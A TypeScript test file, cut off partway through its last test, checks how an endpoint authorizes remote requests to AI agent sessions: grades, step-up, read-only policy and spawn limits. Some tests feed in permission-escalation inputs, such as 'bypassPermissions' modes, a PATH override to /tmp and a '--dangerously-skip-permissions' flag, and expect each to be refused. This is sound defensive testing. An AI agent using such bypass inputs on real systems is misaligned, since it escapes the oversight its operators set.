// Authorization at the endpoint (O10 M5; RL §5.5, §5.6, §5.10, §6.3; acceptance 8 and acceptance 4's ceiling and
// checkout cases). Every request reaches its route through a real RL2 channel to a started, enrolled endpoint (its direct
// listener on a fake tailnet table, listened on at loopback), and is decided by `authorize` before anything runs. The
// executors M7 and M8 build are stood in for by echoes that say what was authorized. The fake services answer the reads
// authorization makes (`session.status` for a lane B session's engine id, `session.pendingRequest` for the kind of a
// pending request, and `session.queue.list`); the sources M6 fills from RL10 are fakes.
//
// The org: A, an admin who owns the machine (devices a1 and a2); B, a member (b1, a Mac, and bw, the phone's web-cards
// device with a passkey); C, a member (c1). Sessions on the machine, lane B by appSessionId → engine id → record and
// lane A by engine id → record, each with the ownership and access its tests need.
import type { Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { base64urlEncode, generateSigningKey, keyId, memoryOrgView, NO_CERTIFICATES, signRecord, SIGNING_DOMAINS, type Action, type Channel, type ChannelMessage, type Grant, type OrgState, type SignedOrgState, type SigningKey } from 'org-protocol';
import * as z from 'zod';
import { afterEach, beforeAll, describe, expect, it } from 'vitest';
import { SoftwareAuthenticator } from '../../apps/org-protocol/test-support/authenticator.ts';
import { TestDevice as Device } from '../../apps/org-protocol/test-support/test-device.ts';
import { gradeOf, type GradeSpec } from '@shared/ipc/grades';
import { REGISTRY, type WireRegistry } from '@shared/ipc/registry';
import type { IpcErrorCode } from '@shared/ipc/errors';
import type { HostResponse } from '@shared/ipc/host-protocol';
import { createEndpoint, type Endpoint } from '../../src/endpoint';
import { Authorizer, type AuthorizeContext } from '../../src/endpoint/authorize';
import { OFFERS, type Offers } from '../../src/endpoint/offers';
import { rankAtLeast, sessionRank } from '../../src/endpoint/grades';
import { readMember } from '../../src/endpoint/rl10/members';
import { EndpointOrg } from '../../src/endpoint/org-sync';
import type { SessionRecord, SessionTarget } from '../../src/endpoint/sources';
import { EndpointState } from '../../src/endpoint/state/store';
import { dialDirect } from './carriers';
import { fakeServices, type FakeServices } from './fake-services';
import { endorsed, genesis, iso, memberId, newDevice, revokedDevice, successor, type TestDevice } from './org-fixtures';

const ORG = 'org-m5';
const TAILNET = '100.101.102.104';
const HUB = 'http://127.0.0.1:9';
const RP_ID = 'hub.example';
const CHECKOUT = '/work/repo';
const sleep = (ms: number) => new Promise<void>((resolve) => setTimeout(resolve, ms));

const A = memberId();
const B = memberId();
const C = memberId();
let a1: TestDevice;
let a2: TestDevice;
let b1: TestDevice;
let bw: TestDevice;
let c1: TestDevice;
let passkey: SoftwareAuthenticator;
let recovery: SigningKey;

beforeAll(async () => {
  a1 = await newDevice('a1');
  a2 = await endorsed(ORG, A, await newDevice('a2'), a1);
  b1 = await newDevice('b1');
  const phone = await newDevice('bw', 'web-cards');
  const passkeyKey = await generateSigningKey();
  passkey = new SoftwareAuthenticator(passkeyKey, base64urlEncode(crypto.getRandomValues(new Uint8Array(16))), RP_ID);
  // A web-cards device holds no step-up key (RL §5.10); its passkey signs its answers.
  const card = { ...phone.device, passkey: passkey.passkey };
  delete card.stepUpPub;
  bw = await endorsed(ORG, B, { ...phone, device: card }, b1);
  c1 = await newDevice('c1');
  recovery = await generateSigningKey();
});

// ---- The machine's sessions, as the fake services and the fake sources hold them ------------------------------------

/** Lane B: appSessionId → the engine's session id (`session.status`). */
/** The question sheet's C3 M2: a session's sheet is named by the engine's id (`sheet.*`'s `session`). */
const SHEET_SESSION = '5eed0000-0000-4000-8000-000000000004';
const ENGINE: Record<string, string> = {
  'app-own': 'eng-own',
  'app-shared': 'eng-shared',
  'app-approve': 'eng-approve',
  'app-orgview': 'eng-orgview',
  'app-private': 'eng-private',
  'app-b': 'eng-b',
  'app-norecord': 'eng-norecord',
};
const record = (lane: 'A' | 'B', session: string, fields: Omit<SessionRecord, 'lane' | 'session'>): SessionRecord => ({ lane, session, ...fields });
const RECORDS: SessionRecord[] = [
  record('B', 'eng-own', { owners: ['@machine'] }),
  record('B', 'eng-shared', { owners: [A], shares: [{ member: B, grade: 'converse' }] }),
  record('B', 'eng-approve', { owners: [A], shares: [{ member: B, grade: 'approve' }] }),
  record('B', 'eng-orgview', { owners: [A], access: 'org-view' }),
  record('B', 'eng-private', { owners: [A], access: 'private' }),
  record('B', 'eng-b', { owners: [B] }),
  record('A', 'la-approve', { owners: [A], shares: [{ member: B, grade: 'approve' }], launch: 'L1' }),
  record('A', 'la-converse', { owners: [A], shares: [{ member: B, grade: 'converse' }], launch: 'L1' }),
  record('A', 'la-b', { owners: [B], launch: 'L1' }),
  record('A', 'la-orgview', { owners: [A], access: 'org-view', launch: 'L1' }),
  record('A', SHEET_SESSION, { owners: [A], launch: 'L1' }), // the question sheet's C3 M2: a terminal session with a sheet
];
/** requestId → the kind of the event that opened it (`session.pendingRequest`). */
const PENDING: Record<string, string> = { 'rq-question': 'question.requested', 'rq-ask': 'maws.ask.opened', 'rq-perm': 'permission.requested', 'rq-plan': 'plan.requested' };

const ok = (value: unknown): HostResponse => ({ t: 'res', id: '0', ok: true, value });
const refused = (code: IpcErrorCode): HostResponse => ({ t: 'res', id: '0', ok: false, error: { code, message: code } });

/** The engine host's answers to the reads authorization makes; anything else is refused, and counted. */
function engineHost(seen: string[]) {
  return async (owner: string, name: string, input: unknown): Promise<HostResponse> => {
    seen.push(name);
    const { appSessionId, requestId } = input as { appSessionId?: string; requestId?: string };
    // The machine's index holds no record of these sessions (P5 O7 M2): the engine host places each.
    if (owner === 'machine' && name === 'session.get') return ok(null);
    if (owner !== 'engine-host') return refused('unknown_command');
    if (name === 'session.status') return appSessionId !== undefined && ENGINE[appSessionId] !== undefined ? ok({ appSessionId, engineSessionId: ENGINE[appSessionId], launchId: 'launch-1' }) : refused('internal');
    if (name === 'session.pendingRequest') {
      // As the engine host answers: a session it holds no stream for is an error; so is an outage.
      if (appSessionId === undefined || ENGINE[appSessionId] === undefined || requestId === 'rq-internal') return refused('internal');
      if (requestId === 'rq-outage') return refused('host_unavailable');
      return ok({ event: requestId !== undefined && PENDING[requestId] !== undefined ? { kind: PENDING[requestId], requestId } : null });
    }
    if (name === 'session.queue.list') return ok({ entries: [{ queueId: 'q1', appSessionId, content: '/clear', createdAt: iso(Date.now()), state: 'queued', messageUuid: null, submittedAt: null, uncertain: false, steer: false }], paused: true });
    return refused('unknown_command');
  };
}

// ---- A started, enrolled endpoint ---------------------------------------------------------------------------------

type Fixture = {
  endpoint: Endpoint;
  services: FakeServices;
  ref: string;
  key: SigningKey;
  chain: SignedOrgState[];
  reads: string[];
  port: () => number;
};
const started: Fixture[] = [];

afterEach(async () => {
  for (const f of started.splice(0)) {
    await f.endpoint.stop();
    f.services.cleanup();
  }
});

type Options = { offers?: Offers; gradeOf?(name: string): GradeSpec | undefined; registry?: WireRegistry; settingsMode?: string };

async function start(options: Options = {}): Promise<Fixture> {
  const services = fakeServices();
  const reads: string[] = [];
  services.dispatch = engineHost(reads);
  const ref = services.machine.ref;
  const key = await generateSigningKey(true);
  const kid = await keyId(key.pub);
  const s1 = await genesis(ORG, A, a1, recovery);
  const s2 = await successor(s1, [a1], (s) => {
    s.members[0].devices.push(a2.device);
    s.members.push({ id: B, email: 'b@example.com', role: 'member', devices: [b1.device, bw.device] });
    s.members.push({ id: C, email: 'c@example.com', role: 'member', devices: [c1.device] });
    s.machines.push({ name: 'mini', ref, pub: key.pub, owners: [A] });
    s.machineNames.push({ name: 'mini', ref });
  });
  const state = EndpointState.open(services.machine.stateDir);
  state.setMachineKey({ version: 1, keyId: kid, jwk: (await crypto.subtle.exportKey('jwk', key.privateKey)) as JsonWebKey, created: iso(Date.now()) });
  state.setLedger({ version: 1, heldKeys: [kid], grants: {}, highWater: {} });
  state.setEnrollment({ version: 1, state: 'org-listed', name: 'mini', ref, org: ORG, hub: HUB, enrollment: 'e'.repeat(32), credentials: { clientId: 'id', clientSecret: 'secret' }, at: iso(Date.now()) });
  state.setOrg({ version: 1, org: ORG, pinned: { roots: s1.state.root.keys, recoveryPub: recovery.pub }, head: null, chain: [], hashes: [], certificates: NO_CERTIFICATES, acceptedTransitions: [], highWater: 0 });
  await new EndpointOrg(state, { log: () => {} }).adopt([s1, s2], []);
  let port = 0;
  const listen = (server: Server) =>
    new Promise<number>((resolve, reject) => {
      server.once('error', reject);
      server.listen(0, '127.0.0.1', () => resolve((port = (server.address() as AddressInfo).port)));
    });
  const records = new Map(RECORDS.map((r) => [`${r.lane}:${r.session}`, r]));
  const endpoint = createEndpoint({
    sleep: (ms) => sleep(Math.min(ms, 50)),
    env: { MAWS_ENDPOINT_DIRECT: '1' },
    direct: { interfaces: () => ({ utun4: [{ address: TAILNET, family: 'IPv4', internal: false, netmask: '255.255.255.255', mac: '00:00:00:00:00:00', cidr: null }] }), listen },
    authorization: {
      records: { record: (t: SessionTarget) => records.get(`${t.lane}:${t.session}`) ?? null, onChange: () => () => {} },
      checkouts: { known: (path) => path === CHECKOUT },
      settingsMode: () => options.settingsMode ?? 'default',
      offers: options.offers,
      gradeOf: options.gradeOf,
      registry: options.registry,
    },
  });
  await endpoint.start(services);
  // M7 and M8 stand in: an authorized request is echoed back with what authorization resolved.
  endpoint.gate.setExecutors({
    call: (channel, m, decision) => void channel.send({ t: 'result', id: m.id, ok: true, output: { target: decision.target ?? null } }),
    act: (channel, m) => void channel.send({ t: 'ack', opId: m.action.opId, state: 'accepted' }),
    sub: (channel, m) => void channel.send({ t: 'subbed', sub: m.sub, mode: 'snapshot', epoch: 'e1', seq: 0 }),
  });
  const f: Fixture = { endpoint, services, ref, key, chain: [s1, s2], reads, port: () => port };
  started.push(f);
  for (let i = 0; port === 0; i++) {
    if (i > 200) throw new Error('the direct listener never bound');
    await sleep(10);
  }
  return f;
}

// ---- A device on a channel ------------------------------------------------------------------------------------------

type Remote = { device: Device; channel: Channel; inbox: ChannelMessage[] };

async function open(f: Fixture, who: TestDevice, member: string): Promise<Remote> {
  const clientClass = who.device.class;
  const device = new Device({
    identity: { org: ORG, member, device: who.device.id, clientClass, channelKey: who.channel, build: 'grades', capabilities: [] },
    org: memoryOrgView({ chain: [...f.chain] }),
    ...(clientClass === 'web-cards' ? { authenticator: passkey } : { stepUpKey: who.stepUp }),
  });
  const channel = await device.open(() => dialDirect(`ws://127.0.0.1:${f.port()}`), f.ref);
  const inbox: ChannelMessage[] = [];
  channel.onMessage((m) => void inbox.push(m));
  return { device, channel, inbox };
}

/** The first message from `from` on that `match` takes. */
async function answer(remote: Remote, from: number, match: (m: ChannelMessage) => boolean): Promise<ChannelMessage> {
  for (let i = 0; i < 600; i++) {
    const found = remote.inbox.slice(from).find(match);
    if (found !== undefined) return found;
    await sleep(5);
  }
  throw new Error('no answer within 3 s');
}

/** `ok` when the request was authorized, else the refusal's reason. */
async function call(remote: Remote, name: string, input?: unknown): Promise<string> {
  const id = crypto.randomUUID();
  const from = remote.inbox.length;
  await remote.channel.send({ t: 'call', id, name, input: input ?? null });
  const m = (await answer(remote, from, (x) => x.t === 'result' && x.id === id)) as unknown as { ok: boolean; error?: { code: string } };
  return m.ok ? 'ok' : m.error!.code;
}

async function send(remote: Remote, action: Action): Promise<string> {
  const from = remote.inbox.length;
  await remote.channel.send({ t: 'act', action });
  const m = (await answer(remote, from, (x) => x.t === 'ack' && x.opId === action.opId)) as unknown as { state: string; reason?: string };
  return m.state === 'accepted' ? 'ok' : m.reason!;
}

async function subscribe(remote: Remote, session: { lane: 'A' | 'B'; id: string }, view?: 'full' | 'cards'): Promise<string> {
  const sub = crypto.randomUUID();
  const from = remote.inbox.length;
  await remote.channel.send({ t: 'sub', sub, session, ...(view === undefined ? {} : { view }), cursor: null, credit: 65536 } as ChannelMessage);
  const m = (await answer(remote, from, (x) => (x.t === 'subbed' || x.t === 'ended') && x.sub === sub)) as { t: string; reason?: string };
  return m.t === 'subbed' ? 'ok' : m.reason!;
}

/** A lane B action on `appSessionId`: the command's input as `args`, the session and its context named. */
function laneB(f: Fixture, remote: Remote, name: string, appSessionId: string, args: Record<string, unknown> = {}): Action {
  return remote.device.action({ machine: f.ref, action: name, session: appSessionId, context: { lane: 'B', launchId: 'launch-1', engineSessionId: ENGINE[appSessionId] ?? 'none' }, args: { appSessionId, ...args } });
}

/** A lane A action (`sminos.<rpc>`) on the engine session `session`. */
function laneA(f: Fixture, remote: Remote, rpc: string, session: string, args: Record<string, unknown> = {}): Action {
  return remote.device.action({ machine: f.ref, action: `sminos.${rpc}`, session, context: { lane: 'A', session, launch: 'L1' }, args: { session, ...args } });
}

function spawn(f: Fixture, remote: Remote, args: Record<string, unknown> = {}): Action {
  return remote.device.action({ machine: f.ref, action: 'sminos.spawn', args: { checkout: CHECKOUT, brief: 'do the thing', ...args } });
}

const digest = (request: string) => ({ session: 'la-approve', request, tool: 'Bash', input_sha256: '0'.repeat(64) });

async function grant(f: Fixture, member: string, edit: Partial<Grant> = {}, by: TestDevice = a1): Promise<string> {
  const body: Grant = { org: ORG, machine: f.ref, machineKey: await keyId(f.key.pub), member, rights: ['spawn'], version: 1, issued: iso(Date.now()), ...edit };
  return (await f.endpoint.cli('grant', ['-'], JSON.stringify(await signRecord(SIGNING_DOMAINS.grant, body, by.stepUp.privateKey, by.stepUp.pub)))).out;
}

async function deliver(f: Fixture, edit: (s: OrgState) => void | Promise<void>): Promise<void> {
  const next = await successor(f.chain[f.chain.length - 1], [a1], edit);
  const out = await f.endpoint.cli('revoke', ['-'], JSON.stringify(next));
  expect(out.code, out.out).toBe(0);
  f.chain.push(next);
}

// ---- The tests ------------------------------------------------------------------------------------------------------

describe('only what is offered crosses', () => {
  it('refuses a name the offer table doesn’t hold, graded or not (`not-offered`)', async () => {
    const f = await start();
    const a = await open(f, a1, A);
    expect(await call(a, 'session.deletions.list', {})).toBe('not-offered'); // U9 offers `session.list` (the archived read)
    expect(await call(a, 'files.reveal', { appSessionId: 'app-own', path: 'README.md' })).toBe('not-offered');
    expect(await call(a, 'pty.list', {})).toBe('not-offered');
    expect(await call(a, 'documents.open', {})).toBe('not-offered');
    expect(await send(a, laneB(f, a, 'session.launch', 'app-own'))).toBe('not-offered');
    expect(await send(a, laneA(f, a, 'resume', 'la-approve'))).toBe('not-offered');
    expect(await send(a, laneB(f, a, 'session.status', 'app-own'))).toBe('not-offered');
    // An offered action asked for as a call must be an act.
    expect(await call(a, 'session.send', { appSessionId: 'app-own', content: 'hi' })).toBe('act-required');
  });

  // The question sheet's C4 (T11): no caller through the endpoint mints a pairing code, lists or unpairs a browser of
  // the sheet's local page. The machine's owner asks each, as a call and as an act: none is offered. Were one offered by
  // mistake, its `internal` grade is a routing class no remote caller is admitted at.
  it('refuses the sheet page’s pairing commands to a remote caller, the machine’s owner included', async () => {
    const sheet = ['daemon.sheetPair', 'daemon.sheetBrowsers', 'daemon.sheetUnpair'] as const;
    const inputs: Record<(typeof sheet)[number], unknown> = { 'daemon.sheetPair': null, 'daemon.sheetBrowsers': null, 'daemon.sheetUnpair': { id: null } };
    const f = await start();
    const a = await open(f, a1, A);
    for (const name of sheet) {
      expect(await call(a, name, inputs[name]), name).toBe('not-offered');
      expect(await send(a, a.device.action({ machine: f.ref, action: name, args: (inputs[name] ?? {}) as Record<string, unknown> })), name).toBe('not-offered');
    }
    const offered: Offers = { ...OFFERS, commands: { ...OFFERS.commands, ...Object.fromEntries(sheet.map((name) => [name, { kind: 'call', executor: 'machine', target: 'machine' }])) } };
    const g = await start({ offers: offered });
    const owner = await open(g, a1, A);
    for (const name of sheet) expect(await call(owner, name, inputs[name]), name).toBe('grade');
  });

  it('refuses an offered name its namespace declares no grade for (`ungraded`), until it declares one', async () => {
    const declared: { grade?: GradeSpec } = {};
    const registry: WireRegistry = { ...REGISTRY, commands: { ...REGISTRY.commands, 'fixture.read': { input: z.strictObject({ appSessionId: z.string() }), output: z.unknown(), owner: 'engine-host' } } };
    const offers: Offers = { ...OFFERS, commands: { ...OFFERS.commands, 'fixture.read': { kind: 'call', executor: 'engine-host', target: 'appSessionId' } } };
    const f = await start({ registry, offers, gradeOf: (name) => (name === 'fixture.read' ? declared.grade : gradeOf(name)) });
    const a = await open(f, a1, A);
    expect(await call(a, 'fixture.read', { appSessionId: 'app-own' })).toBe('ungraded');
    declared.grade = 'view';
    expect(await call(a, 'fixture.read', { appSessionId: 'app-own' })).toBe('ok');
  });

  it('refuses an input its command’s schema refuses (`malformed`) and a session-ranked request that names no session (`no-target`)', async () => {
    const f = await start();
    const a = await open(f, a1, A);
    expect(await call(a, 'session.status', { appSessionId: 'app-own', extra: 1 })).toBe('malformed');
    expect(await send(a, a.device.action({ machine: f.ref, action: 'sminos.steer', args: { text: 'hi' } }))).toBe('no-target');
    // The action's own session must be the one its input names.
    expect(await send(a, { ...laneB(f, a, 'session.interrupt', 'app-own', { cancelEngineQueued: false }), session: 'app-shared' })).toBe('malformed');
  });
});

describe('one command of each grade class, refused below its grade (acceptance 8, over a fixture table)', () => {
  const fixture: Offers = {
    ...OFFERS,
    commands: {
      ...OFFERS.commands,
      'files.read': { kind: 'call', executor: 'main', target: 'appSessionId' },
      'files.write': { kind: 'act', executor: 'main', target: 'appSessionId' },
      'pty.spawn': { kind: 'act', executor: 'pty-host', target: 'machine' },
      'settings.set': { kind: 'act', executor: 'main', target: 'machine' },
      'host.status': { kind: 'call', executor: 'main', target: 'machine' },
      'session.mcpAuthenticate': { kind: 'act', executor: 'engine-host', target: 'appSessionId' },
      'session.ui.press': { kind: 'act', executor: 'engine-host', target: 'appSessionId' },
    },
  };
  const ptySpawn = (f: Fixture, remote: Remote) => remote.device.action({ machine: f.ref, action: 'pty.spawn', args: { appSessionId: 'app-own', label: 't1', cwd: CHECKOUT, cols: 80, rows: 24 } });

  it('a `view` read on a session the member holds nothing on', async () => {
    const f = await start({ offers: fixture });
    const c = await open(f, c1, C);
    expect(await call(c, 'files.read', { appSessionId: 'app-private', path: 'README.md' })).toBe('grade');
    expect(await call(c, 'files.read', { appSessionId: 'app-orgview', path: 'README.md' })).toBe('ok');
    expect(await call(c, 'files.read', { appSessionId: 'app-norecord', path: 'README.md' })).toBe('grade');
    const a = await open(f, a1, A);
    expect(await call(a, 'files.read', { appSessionId: 'app-private', path: 'README.md' })).toBe('ok');
  });

  it('a `manage` write by a member who may only converse', async () => {
    const f = await start({ offers: fixture });
    const b = await open(f, b1, B);
    const write = (remote: Remote) => laneB(f, remote, 'files.write', 'app-shared', { path: 'a.txt', content: 'x', expectedHash: '0'.repeat(64) });
    expect(await send(b, write(b))).toBe('grade');
    const a = await open(f, a1, A);
    expect(await send(a, write(a))).toBe('ok');
  });

  it('`pty.spawn` without the shell right; an owner’s without step-up, a `shell` grant holder’s only with one', async () => {
    const f = await start({ offers: fixture });
    const b = await open(f, b1, B);
    expect(await send(b, ptySpawn(f, b))).toBe('grade');
    const a = await open(f, a1, A);
    expect(await send(a, ptySpawn(f, a))).toBe('ok');
    expect(await grant(f, B, { rights: ['shell'] })).toBe(`kept: version 1 for member ${B}, shell`);
    expect(await send(b, ptySpawn(f, b))).toBe('step-up');
    expect(await send(b, await b.device.stepUp(ptySpawn(f, b)))).toBe('ok');
  });

  it('a `machine-admin` command (a `settings.*` one), and an admin’s needs step-up', async () => {
    const f = await start({ offers: fixture });
    const b = await open(f, b1, B);
    const set = (remote: Remote) => remote.device.action({ machine: f.ref, action: 'settings.set', args: {} });
    expect(await send(b, set(b))).toBe('grade');
    const a = await open(f, a1, A);
    expect(await send(a, set(a))).toBe('step-up');
    expect(await send(a, await a.device.stepUp(set(a)))).toBe('ok');
  });

  it('the routing classes, refused from an owner too', async () => {
    const f = await start({ offers: fixture });
    const a = await open(f, a1, A);
    expect(await call(a, 'host.status')).toBe('grade');
    expect(await call(a, 'host.status', {})).toBe('grade');
    expect(await send(a, await a.device.stepUp(laneB(f, a, 'session.mcpAuthenticate', 'app-own', { serverName: 's', redirectUri: null })))).toBe('grade');
  });

  it('`no-rule` for a by-effect command nobody has read for remote use (`session.ui.press`)', async () => {
    const f = await start({ offers: fixture });
    const a = await open(f, a1, A);
    expect(await send(a, laneB(f, a, 'session.ui.press', 'app-own', { plugin: 'p', handle: 1 }))).toBe('no-rule');
  });
});

// The question sheet's C3 M2 (docs/doperpowers/plans/2026-11-23-question-sheet-c3-maws-app.md §D): a machine's sheets
// are a window's on that machine alone. Offered by a fixture table as a call and as an act, so the refusal is the grade's
// own and not the offer table's, each that names a session is refused `no-rule` to the machine's owner, by either path.
// `sheet.list` names none, and a `view` floor with no session is refused at the floor (`no-target`) before its row is
// read: C6 places it per session when it writes its rule.
describe('the sheet, refused to every remote caller until C6', () => {
  const inputs: Record<string, Record<string, unknown>> = {
    'sheet.list': {},
    'sheet.read': { session: SHEET_SESSION },
    'sheet.body': { session: SHEET_SESSION, of: { ref: 'a'.repeat(64) } },
    'sheet.put': { session: SHEET_SESSION, lines: [{ v: 1, key: 'page-00000001', kind: 'dismiss', id: 'q1', by: 'page' }] },
    'sheet.upload': { session: SHEET_SESSION, mediaType: 'image/png', data: 'iVBORw0KGgo=' },
    // the question sheet's C6.1 M1: the view and its lookups join them until M2 offers them
    'sheet.view': { session: SHEET_SESSION },
    'sheet.lookup': { session: SHEET_SESSION, keys: ['page-00000001'] },
  };
  const offered = (kind: 'call' | 'act'): Offers => ({
    ...OFFERS,
    commands: { ...OFFERS.commands, ...Object.fromEntries(Object.keys(inputs).map((name) => [name, { kind, executor: 'machine', target: name === 'sheet.list' ? 'machine' : 'session' } as const])) },
  });

  it('refuses each by its command path, `no-rule`, an owner included', async () => {
    const f = await start({ offers: offered('call') });
    const a = await open(f, a1, A);
    for (const [name, input] of Object.entries(inputs)) expect(await call(a, name, input), name).toBe(name === 'sheet.list' ? 'no-target' : 'no-rule');
  });

  it('refuses each by its action path, `no-rule`, an owner included', async () => {
    const f = await start({ offers: offered('act') });
    const a = await open(f, a1, A);
    for (const [name, input] of Object.entries(inputs)) {
      const action = a.device.action({ machine: f.ref, action: name, ...(name === 'sheet.list' ? {} : { session: SHEET_SESSION, context: { lane: 'A', session: SHEET_SESSION, launch: 'L1' } }), args: input });
      expect(await send(a, action), name).toBe(name === 'sheet.list' ? 'no-target' : 'no-rule');
    }
  });

  it('is offered to no remote caller at all by the endpoint’s own table', async () => {
    const f = await start();
    const a = await open(f, a1, A);
    for (const [name, input] of Object.entries(inputs)) expect(await call(a, name, input), name).toBe('not-offered');
  });
});

describe('by effect, through the channel', () => {
  it('grades words by their slash command', async () => {
    const f = await start();
    const b = await open(f, b1, B);
    expect(await send(b, laneB(f, b, 'session.send', 'app-shared', { content: 'please look at the tests' }))).toBe('ok');
    expect(await send(b, laneB(f, b, 'session.send', 'app-shared', { content: '/model claude-opus' }))).toBe('ok');
    expect(await send(b, laneB(f, b, 'session.send', 'app-shared', { content: '/clear' }))).toBe('grade');
    expect(await send(b, laneB(f, b, 'session.steer', 'app-shared', { content: '/compact' }))).toBe('grade');
    expect(await send(b, laneA(f, b, 'command', 'la-converse', { name: 'clear' }))).toBe('grade');
    expect(await send(b, laneA(f, b, 'command', 'la-converse', { name: 'model', args: 'opus' }))).toBe('ok');
    const a = await open(f, a1, A);
    expect(await send(a, laneB(f, a, 'session.send', 'app-shared', { content: '/clear' }))).toBe('ok');
  });

  it('grades an answer by the pending request: a question converse, a permission approve', async () => {
    const f = await start();
    const b = await open(f, b1, B);
    const question = { kind: 'question', answers: { 'Which one?': 'the first' } };
    const allow = { kind: 'permission', decision: 'allow', scope: 'once' };
    expect(await send(b, laneB(f, b, 'session.answer', 'app-shared', { requestId: 'rq-question', answer: question }))).toBe('ok');
    expect(await send(b, laneB(f, b, 'session.answer', 'app-shared', { requestId: 'rq-perm', answer: allow }))).toBe('grade');
    // Called a question, the pending permission still takes approve.
    expect(await send(b, laneB(f, b, 'session.answer', 'app-shared', { requestId: 'rq-perm', answer: question }))).toBe('grade');
    expect(f.reads).toContain('session.pendingRequest');
    const a = await open(f, a1, A);
    expect(await send(a, laneB(f, a, 'session.answer', 'app-shared', { requestId: 'rq-perm', answer: allow }))).toBe('ok');
  });

  it('reads nothing of a session the caller holds no rank on, so a refusal can’t tell a private session from none', async () => {
    const f = await start();
    const c = await open(f, c1, C);
    const question = { kind: 'question', answers: { 'Which one?': 'the first' } };
    expect(await send(c, laneB(f, c, 'session.answer', 'app-private', { requestId: 'rq-question', answer: question }))).toBe('grade');
    expect(await send(c, laneB(f, c, 'session.answer', 'app-ghost', { requestId: 'rq-question', answer: question }))).toBe('grade');
    expect(f.reads).not.toContain('session.pendingRequest');
    // A read that fails for its session is `grade`; only a host that can't answer now is `unavailable`.
    const a = await open(f, a1, A);
    expect(await send(a, laneB(f, a, 'session.answer', 'app-own', { requestId: 'rq-internal', answer: question }))).toBe('grade');
    expect(await send(a, laneB(f, a, 'session.answer', 'app-own', { requestId: 'rq-outage', answer: question }))).toBe('unavailable');
  });

  it('takes manage to unpause a queue (one holding `/clear` here) or promote an entry, converse to pause it', async () => {
    const f = await start();
    const b = await open(f, b1, B);
    expect(await send(b, laneB(f, b, 'session.queue.setPaused', 'app-shared', { paused: false }))).toBe('grade');
    expect(await send(b, laneB(f, b, 'session.queue.promote', 'app-shared', { queueId: 'q1' }))).toBe('grade');
    expect(await send(b, laneB(f, b, 'session.queue.setPaused', 'app-shared', { paused: true }))).toBe('ok');
    const a = await open(f, a1, A);
    expect(await send(a, laneB(f, a, 'session.queue.setPaused', 'app-shared', { paused: false }))).toBe('ok');
  });
});

describe('lane A’s actions and the machine’s reads', () => {
  it('grades the RPCs by §G’s table', async () => {
    const f = await start();
    const b = await open(f, b1, B);
    expect(await send(b, laneA(f, b, 'steer', 'la-converse', { text: 'go on' }))).toBe('ok');
    expect(await send(b, laneA(f, b, 'interrupt', 'la-converse'))).toBe('ok');
    expect(await send(b, laneA(f, b, 'decide', 'la-converse', { digest: digest('r1'), decision: 'allow' }))).toBe('grade');
    expect(await send(b, laneA(f, b, 'compact', 'la-approve'))).toBe('grade');
    expect(await send(b, laneA(f, b, 'steer', 'la-unknown', { text: 'go on' }))).toBe('grade');
    expect(await call(b, 'sminos.rows', { session: 'la-converse' })).toBe('ok');
    expect(await call(b, 'sminos.rows', { session: 'la-unknown' })).toBe('grade');
  });

  it('grades `send` by its text, as `session.send`’s: plain text and a converse command at converse, `/clear` at manage', async () => {
    const f = await start();
    const c = await open(f, c1, C);
    expect(await send(c, laneA(f, c, 'send', 'la-orgview', { text: 'hello' }))).toBe('grade');
    const b = await open(f, b1, B);
    expect(await send(b, laneA(f, b, 'send', 'la-converse', { text: 'please look at the tests' }))).toBe('ok');
    expect(await send(b, laneA(f, b, 'send', 'la-converse', { text: '/model opus' }))).toBe('ok');
    expect(await send(b, laneA(f, b, 'send', 'la-converse', { text: '/clear' }))).toBe('grade');
    expect(await send(b, laneA(f, b, 'send', 'la-converse', { text: ' /clear' }))).toBe('grade');
    const a = await open(f, a1, A);
    expect(await send(a, laneA(f, a, 'send', 'la-converse', { text: '/clear' }))).toBe('ok');
  });

  it('answers the listings call to every member, and serves session reads by rank', async () => {
    const f = await start();
    const c = await open(f, c1, C);
    expect(await call(c, 'endpoint.listings', {})).toBe('ok');
    expect(await call(c, 'session.status', { appSessionId: 'app-orgview' })).toBe('ok');
    expect(await call(c, 'session.status', { appSessionId: 'app-shared' })).toBe('grade');
  });
});

describe('subscriptions', () => {
  it('needs view for a full subscription and ownership for the cards view', async () => {
    const f = await start();
    const c = await open(f, c1, C);
    expect(await subscribe(c, { lane: 'B', id: 'app-private' })).toBe('grade');
    expect(await subscribe(c, { lane: 'B', id: 'app-orgview' })).toBe('ok');
    expect(await subscribe(c, { lane: 'B', id: 'app-orgview' }, 'cards')).toBe('grade');
    const a = await open(f, a1, A);
    expect(await subscribe(a, { lane: 'B', id: 'app-own' }, 'cards')).toBe('ok');
    expect(await subscribe(a, { lane: 'A', id: 'la-converse' }, 'full')).toBe('ok');
    const b = await open(f, b1, B);
    expect(await subscribe(b, { lane: 'A', id: 'la-converse' }, 'cards')).toBe('grade');
  });
});

describe('policy applies to effects, not envelopes', () => {
  it('read-only refuses a converse-graded act and serves a view call and a subscription', async () => {
    const f = await start();
    expect((await f.endpoint.cli('policy', ['--read-only', 'on'])).code).toBe(0);
    const a = await open(f, a1, A);
    expect(await send(a, laneB(f, a, 'session.send', 'app-own', { content: 'hi' }))).toBe('read-only');
    expect(await send(a, await a.device.stepUp(spawn(f, a)))).toBe('read-only');
    expect(await call(a, 'session.status', { appSessionId: 'app-own' })).toBe('ok');
    expect(await subscribe(a, { lane: 'B', id: 'app-own' })).toBe('ok');
  });

  it('bounds a spawn’s permission mode by the ceiling, its checkout by the known ones, and its args by the allow-list', async () => {
    const f = await start({ settingsMode: 'acceptEdits' });
    const a = await open(f, a1, A);
    const stepped = async (args: Record<string, unknown>) => send(a, await a.device.stepUp(spawn(f, a, args)));
    // The ceiling `settings` reads the machine's defaultMode (here acceptEdits).
    expect(await stepped({ permission_mode: 'acceptEdits' })).toBe('ok');
    expect(await stepped({ permission_mode: 'auto' })).toBe('ceiling');
    expect(await stepped({})).toBe('ok');
    expect((await f.endpoint.cli('policy', ['--ceiling', 'default'])).code).toBe(0);
    expect(await stepped({ permission_mode: 'bypassPermissions' })).toBe('ceiling');
    expect(await stepped({ permission_mode: 'plan' })).toBe('ok');
    expect(await stepped({ permission_mode: 'yolo' })).toBe('ceiling');
    expect(await stepped({ checkout: '/elsewhere' })).toBe('unknown-checkout');
    expect(await stepped({ env: { PATH: '/tmp' } })).toBe('spec-field');
    expect(await stepped({ flags: ['--dangerously-skip-permissions'] })).toBe('spec-field');
  });

  it('holds a switch to Bypass permissions from another machine to the ceiling, now that every launch admits one', async () => {
    const f = await start({ settingsMode: 'acceptEdits' });
    const a = await open(f, a1, A);
